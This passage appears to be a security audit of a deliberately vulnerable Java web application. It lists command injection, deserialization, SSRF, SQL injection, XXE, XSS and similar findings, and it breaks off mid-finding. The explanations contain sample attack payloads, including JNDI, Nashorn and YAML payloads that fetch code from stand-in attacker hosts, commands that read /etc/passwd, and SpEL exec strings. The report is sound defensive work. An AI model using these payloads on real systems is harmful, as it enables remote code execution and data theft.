
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Unauthenticated RMI endpoint exposed to arbitrary deserialization attacks
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application starts an RMI registry on port 1099 with no authentication, transport-level security (no SSL/socket filters), and no access restriction. Java RMI endpoints (both the registry and the exported remote object) accept and deserialize arbitrary Java objects from any client that can reach the port. An attacker with network access can send crafted serialized object payloads (e.g., via ysoserial) to exploit gadget chains present on the classpath, resulting in remote code execution on the server. Even without a usable gadget chain, any unauthenticated client can enumerate and invoke the bound remote object. The registry should be bound to a restricted interface, protected by a firewall/security manager, and clients should use authenticated, encrypted connections.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection via user-controlled `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a command string executed by `sh -c`. An attacker can request `/codeinject?filepath=/tmp;cat /etc/passwd` (or use `|`, `&&`, backticks, `$(...)`) to execute arbitrary commands on the server with the privileges of the application, leading to full system compromise.

### [CRITICAL] OS command injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` HTTP header is concatenated into a shell command. Sending `Host: hacked;cat /etc/passwd` (e.g., via curl with a custom Host header) executes arbitrary commands on the server, resulting in remote code execution.

### [MEDIUM] Command injection relies on blacklist filtering rather than safe API
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:53-57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
...
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The "secured" endpoint still passes user input into `sh -c`, relying on a blacklist filter (`SecurityUtil.cmdFilter`). Blacklist-based command filtering is commonly bypassable (e.g., encoding tricks, newline characters, or metacharacters not covered by the filter), so this remains a command injection risk. The safe fix is to avoid `sh -c` and pass arguments directly to `ProcessBuilder` without a shell.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin in Access-Control-Allow-Origin with Credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28-29`
- **CWE**: CWE-942 / CWE-346
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint reflects any attacker-supplied `Origin` header verbatim into `Access-Control-Allow-Origin` while enabling `Access-Control-Allow-Credentials: true`. An attacker hosting a malicious page can make a victim's browser send a credentialed cross-origin request (e.g., `fetch("https://victim/cors/vuln/origin", {credentials:"include"})`) and read the response (the user's private `info` JSON) via JavaScript, since the browser will accept the response as same-origin to the attacker's origin. This is a classic exploitable CORS misconfiguration enabling data theft.

### [HIGH] Reflected Origin with Credentials in "secure" endpoint bypassable via null/whitelisted origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:110-115`
- **CWE**: CWE-942
- **Evidence**:
```
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
return LoginUtils.getUserInfo2JsonStr(request);
```
- **Explanation**: The check relies entirely on `SecurityUtil.checkURL`. If that validation is weak (e.g., uses `startsWith`/`contains` matching or accepts subdomains of the whitelist), an attacker can use an origin like `http://joychou.org.evil.com` or `http://evil-joychou.org` to pass the check, and the reflected origin plus `Allow-Credentials: true` lets the attacker read the logged-in user's info (`LoginUtils.getUserInfo2JsonStr`) cross-origin. Additionally, when `origin` is null the code still sets the header to `null` with credentials allowed, which some browsers treat as a valid reflected origin for sandboxed/sent-from-file contexts, enabling credentialed cross-origin reads.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49-50`
- **CWE**: CWE-502
- **Evidence**:
```
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie value is fully attacker-controlled and is Base64-decoded then passed directly to a native `ObjectInputStream.readObject()` with no class filtering. An attacker can supply a ysoserial gadget-chain payload (e.g. CommonsCollections) in the cookie to achieve unauthenticated remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization via `enableDefaultTyping` (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91-93`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `payload` request parameter is deserialized with default typing enabled, allowing the attacker to specify arbitrary classes (e.g. JNDI-based gadgets like `JndiRealmFactory`, as noted in the code comment at line 87). This enables remote code execution via well-known Jackson polymorphic typing gadget chains.

### [MEDIUM] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-697
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: Deserialization protection relies on a blacklist (`AntObjectInputStream`) rather than a whitelist or no deserialization at all. Blacklists are inherently incomplete — any gadget class not on the list (newer/less-known gadget chains, other libraries on the classpath) still permits RCE. The endpoint still deserializes untrusted attacker-controlled input.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson deserialization of untrusted user input (RCE via autotype gadget)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The endpoint parses attacker-controlled POST body with `JSON.parseObject` without disabling autotype. Depending on the fastjson version, an attacker can supply a `{"@type":...}` payload (e.g. `TemplatesImpl`, `JdbcRowSetImpl` JNDI gadget) to achieve remote code execution or JNDI lookup/SSRF. The `main` method at line 33 even demonstrates the TemplatesImpl RCE gadget with `Feature.SupportNonPublicField`, confirming the vulnerable fastjson usage pattern in this application. Impact: unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal via attacker-controlled filename in `/file/upload`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled and may contain `../` (e.g. `../../etc/cron.d/evil` or `../../webapps/app/shell.jsp`). No sanitization or filename randomization is performed, so an attacker can write arbitrary files to any location writable by the application user, leading to remote code execution (e.g. overwriting cron jobs, JSP webshells, or application config).

### [HIGH] Path traversal in picture upload endpoint despite validation
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The suffix/MIME/content checks validate the file content but never the destination path. A filename like `../../var/www/html/x.jpg` passes the `.jpg` suffix whitelist and image-content check, yet `Files.write` writes outside `/tmp/`. An attacker can plant image-named files (or polyglot files) in arbitrary locations, e.g. overwriting config files or dropping files into web-served directories.

### [LOW] Race condition on shared static `randomFilePath` in `convert()`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```java
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
```
- **Explanation**: `randomFilePath` is a static field written by every concurrent upload request. With concurrent requests, one thread's `deleteFile(randomFilePath)` (line 132) can delete another request's temp file, causing validation to pass/fail incorrectly and leaving orphaned temp files. This is a concurrency flaw affecting the security check flow rather than a directly exploitable injection.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] JWT signature is not verified when parsing the token
- **File**: `src/main/java/org/joychou/controller/Jwt.java:60`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```java
String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
```
- **Explanation**: The `/jwt/getName` endpoint takes the raw `USER_COOKIE` value supplied by the client and passes it to `JwtUtils.getNicknameByJavaJwt`. In this codebase that helper uses `JWT.decode(token)` (java-jwt), which only base64-decodes the token and reads claims **without verifying the HMAC signature**. An attacker can forge an arbitrary JWT (e.g. header `{"alg":"none"}` or a self-signed HMAC with any key) with `{"username":"admin"}` and have the application trust the forged identity. Since the token is also the authentication artifact set by `/jwt/createToken`, any logic relying on this parsed identity results in complete authentication bypass / privilege impersonation. The token must be parsed with a `JWT.require(algorithm).build().verify(token)` call.

### [LOW] Session cookie lacks HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);
cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT authentication cookie is set without `HttpOnly`, so any XSS on the site can read the token via `document.cookie` and reuse it for session hijacking.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI lookup injection via user-controlled log input
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (improper neutralization of special elements in expression language statement) / CWE-502
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-supplied `token` request parameter is passed directly to Log4j2 logging. If a vulnerable Log4j2 version (< 2.15, per the comment "Fix: Update log4j to lastet version") is on the classpath, the message is interpolated and `${jndi:ldap://attacker.com/x}` triggers a JNDI lookup, causing the server to fetch and deserialize a remote class from an attacker-controlled LDAP/RMI server, resulting in unauthenticated remote code execution (Log4Shell, CVE-2021-44228).

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal in `/path_traversal/vul` endpoint
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
```
- **Explanation**: The `filepath` request parameter is used directly to read a file with no validation or canonicalization. An attacker can supply `filepath=../../../../../etc/passwd` (as the comment itself demonstrates) or an absolute path like `/etc/shadow` to read arbitrary files readable by the application process. The file contents are returned Base64-encoded in the HTTP response, giving direct exfiltration of sensitive files (configuration, credentials, source code). The `/path_traversal/sec` endpoint shows the intended fix (a path filter) is available but not applied here.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```
String express = WebUtils.getRequestBody(req);
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The raw HTTP request body is passed directly to `ExpressRunner.execute()`. QLExpress supports full Java syntax, so an attacker can POST an expression such as `new java.net.URLClassLoader([new java.net.URL('http://evil:8888/')]).loadClass('Hello').newInstance()` (as shown in the code's own comment) or `Runtime.getRuntime().exec("...")` to achieve unauthenticated remote code execution on the server. The `/sec` endpoint mitigates this via `setForbidInvokeSecurityRiskMethods`, but `/vuln1` has no sandboxing at all.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec`, allowing an unauthenticated attacker to execute arbitrary OS commands (e.g. `/rce/runtime/exec?cmd=id`) and read the output in the response.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: User-controlled `cmd` is executed through `/bin/sh -c`, enabling arbitrary command execution with shell metacharacters (e.g. `?cmd=whoami;cat /etc/passwd`).

### [CRITICAL] Remote Code Execution via Nashorn `load()` of attacker URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-95
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is embedded into a script that is evaluated; `load("http://attacker/evil.js")` fetches and executes attacker-controlled JavaScript with full Java access (`java.lang.Runtime`), leading to arbitrary code execution.

### [CRITICAL] Unsafe YAML Deserialization Leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: SnakeYAML's default constructor instantiates arbitrary Java classes from YAML tags. A payload like `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]` loads a remote jar and executes attacker code.

### [CRITICAL] Arbitrary Groovy Code Execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-95
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is evaluated as Groovy code, giving unauthenticated attackers full RCE (e.g. `?content="id".execute().text`).

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed with a raw `Statement`. An attacker can inject e.g. `?username=' or '1'='1` to bypass the WHERE clause, or use UNION/stacked payloads to extract or modify data from the `users` table (including password hashes returned directly in the response).

### [CRITICAL] SQL Injection despite PreparedStatement (concatenation before prepare)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The user input is concatenated into the SQL string *before* `prepareStatement` is called, so no parameterization occurs. Payloads like `joychou' or 'a'='a` alter query logic; UNION-based injection can dump arbitrary table data.

### [HIGH] SQL Injection via MyBatis `${}` interpolation (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The mapper method (per the documented query `select * from users where username = 'joychou' or '1'='1'`) interpolates the raw parameter into the SQL (MyBatis `${}`), allowing attackers to inject arbitrary SQL through the `username` parameter and extract or tamper with database contents.

### [HIGH] SQL Injection via MyBatis `${}` interpolation (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: The LIKE query is built by string interpolation (`'%joychou' or '1'='1%'`), so the `username` parameter breaks out of the quoted literal and injects arbitrary SQL conditions, enabling authentication bypass-style logic manipulation and data exfiltration.

### [HIGH] SQL Injection in ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is interpolated into an `ORDER BY` clause where bind parameters cannot be used, so it is concatenated raw (`order by id desc--`). An attacker can inject SQL after the ORDER BY (e.g. via `desc--` to comment out trailing SQL, or error/time-based payloads like `if(1=1,sleep(5),0)`) to extract data or disrupt queries.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Full SSRF via user-controlled URL (multiple endpoints)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.URLConnection` with no protocol or host validation. An attacker can request `file:///etc/passwd`, `http://169.254.169.254/latest/meta-data/` (cloud metadata), or internal services, and the response body is returned to the attacker. The endpoint also follows redirects by default, so even a host allowlist could be bypassed via a redirect.

### [CRITICAL] Full SSRF via URLConnection with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: Same as above — unvalidated user URL is fetched server-side and the response is returned, enabling file read, internal network scanning, and cloud metadata credential theft.

### [CRITICAL] SSRF with arbitrary protocol via `URL.openStream()`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
```
- **Explanation**: No validation of `url` before `openStream()`. Supports `file`, `ftp`, `jar`, `http`, etc. An attacker can read local files (`file:///etc/passwd`) or reach internal services; content is streamed back in the HTTP response. Additionally, the `content-disposition` header value is built from unsanitized user input (header injection via CRLF in the filename).

### [HIGH] SSRF via HttpAsyncClient with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: User-controlled URL fetched server-side with no checks and redirects followed by default; enables internal network access and metadata service exploitation.

### [HIGH] SSRF via Hutool HttpUtil with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: Unvalidated URL fetched and response returned to the attacker; allows access to internal services and cloud metadata endpoints.

### [HIGH] SSRF via RestTemplate with redirects followed
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    ...
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: No URL validation before the request; response is returned to the client, enabling internal SSRF and metadata credential theft.

### [HIGH] DNS rebinding bypass of SSRF check (TOCTOU)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The URL is validated by resolving DNS, then fetched in a separate request that performs its own DNS resolution. By setting the negative TTL to 0 and using a DNS rebinding service, an attacker can pass the check (resolving to a public IP) and then have the actual fetch resolve to `127.0.0.1` or an internal address, bypassing the filter entirely.

### [MEDIUM] HTTP Response header injection via unsanitized filename
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123-125`
- **CWE**: CWE-113
- **Evidence**:
```
String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The filename is derived from the user-supplied URL without sanitization. Depending on the servlet container, CR/LF characters in the URL-derived name can inject additional response headers or split the response (reflected XSS via injected `Content-Type: text/html` header).

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (RCE) via Velocity.evaluate
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The unauthenticated `template` request parameter is passed directly into `Velocity.evaluate`, which evaluates it as a Velocity template. An attacker can inject template directives such as `#set($e="e");$e.getClass().forName("java.lang.Runtime")...` to invoke arbitrary Java methods, achieving unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```
ExpressionParser parser = new SpelExpressionParser();
return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The user-supplied `value` request parameter is parsed and evaluated directly as a SpEL expression with the default (powerful) evaluation context. An attacker can send `?value=T(java.lang.Runtime).getRuntime().exec("open -a Calculator")` (or any arbitrary Java code, e.g. `new java.io...`) to achieve unauthenticated remote code execution on the server.

### [CRITICAL] SpEL Template Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: User-controlled `value` is parsed as a SpEL template and evaluated with a `StandardEvaluationContext`, which permits type references and method invocation. An attacker sends `?value=#{T(java.lang.Runtime).getRuntime().exec('calc')}` to execute arbitrary OS commands, resulting in full server compromise.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via user-controlled URL in redirect view
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-33`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name with no validation or whitelist check. An attacker can craft a link like `/urlRedirect/redirect?url=https://evil.example.com` and any user clicking it is redirected to an attacker-controlled site, enabling phishing and credential-harvesting campaigns that appear to originate from the trusted application.

### [HIGH] Open redirect via user-controlled Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` parameter is placed directly into the `Location` header of a 301 response with no validation. An attacker can redirect victims to arbitrary external sites (e.g., `/urlRedirect/setHeader?url=https://evil.example.com`). Because it returns 301, browsers may cache the redirect, amplifying the impact.

### [HIGH] Open redirect via sendRedirect with unvalidated input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The `url` parameter is passed directly to `HttpServletResponse.sendRedirect()` without any validation. An attacker can redirect users to arbitrary external URLs (e.g., `/urlRedirect/sendRedirect?url=https://evil.example.com`), enabling phishing attacks that leverage the trusted domain. Note the secure variant at line 81-92 (`/sendRedirect/sec`) demonstrates the correct whitelist check via `SecurityUtil.checkURL`, which is absent here.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unencoded request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned directly in the HTTP response body without any HTML encoding. An attacker can craft a URL like `/xss/reflect?xss=<script>alert(1)</script>` and trick a victim into visiting it; the injected script executes in the victim's browser in the application's origin, enabling cookie theft, session hijacking, or defacement.

### [HIGH] Stored XSS via cookie value reflected without encoding
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-46, 55-59`
- **CWE**: CWE-79
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
...
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The attacker-controlled `xss` parameter is stored in a cookie and later returned verbatim by `/xss/stored/show`. An attacker sets the payload via `/xss/stored/store?xss=<script>...</script>` (or sets the cookie directly via JavaScript/HTTP on any path), and any victim visiting `/xss/stored/show` executes the payload in the application's origin — persistent/stored XSS impact.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] XStream deserialization RCE via unrestricted AnyTypePermission
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, allowing arbitrary type instantiation. An attacker can POST a crafted XML payload (e.g., dynamic proxy / EventHandler gadget chains such as `ProcessBuilder` via known XStream gadgets) to `/xstream` with `Content-Type: application/xml`, achieving unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in XMLReader parsing of user-supplied body
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The default XMLReader resolves external entities. An attacker POSTs XML with a DOCTYPE declaring an external entity (e.g. `file:///etc/passwd` or `http://attacker/`), causing local file disclosure or SSRF.

### [HIGH] XXE in SAXBuilder (JDOM2)
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: No features disabling DTDs/external entities; attacker-controlled XML body triggers external entity resolution — file read/SSRF.

### [HIGH] XXE in dom4j SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: Default SAXReader allows external entities in attacker-supplied XML, enabling file disclosure and SSRF.

### [HIGH] XXE in SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());
```
- **Explanation**: Factory not hardened; external entities in request body are resolved.

### [HIGH] XXE in Apache Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Digester parses attacker XML with default entity resolution — file read/SSRF.

### [HIGH] XXE in DocumentBuilder with response echo
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: Unhardened DocumentBuilder parses raw request stream; entity content is even returned in the response body (lines 246-255), making in-band file exfiltration trivial.

### [HIGH] XXE via XInclude
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled without disabling external entities; an `<xi:include href="file:///etc/passwd" parse="text"/>` in the body reads local files (echoed via logger).

### [HIGH] XXE in XMLReader obtained from default SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: No hardening features set; external entities in the POST body are resolved.

### [HIGH] XXE in dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` uses a default SAXReader that resolves external entities (fixed only in dom4j ≥ 2.1.1); attacker-supplied XML enables file read/SSRF.

### [HIGH] XXE via Spring Data ProjectedPayload (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-423`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
```
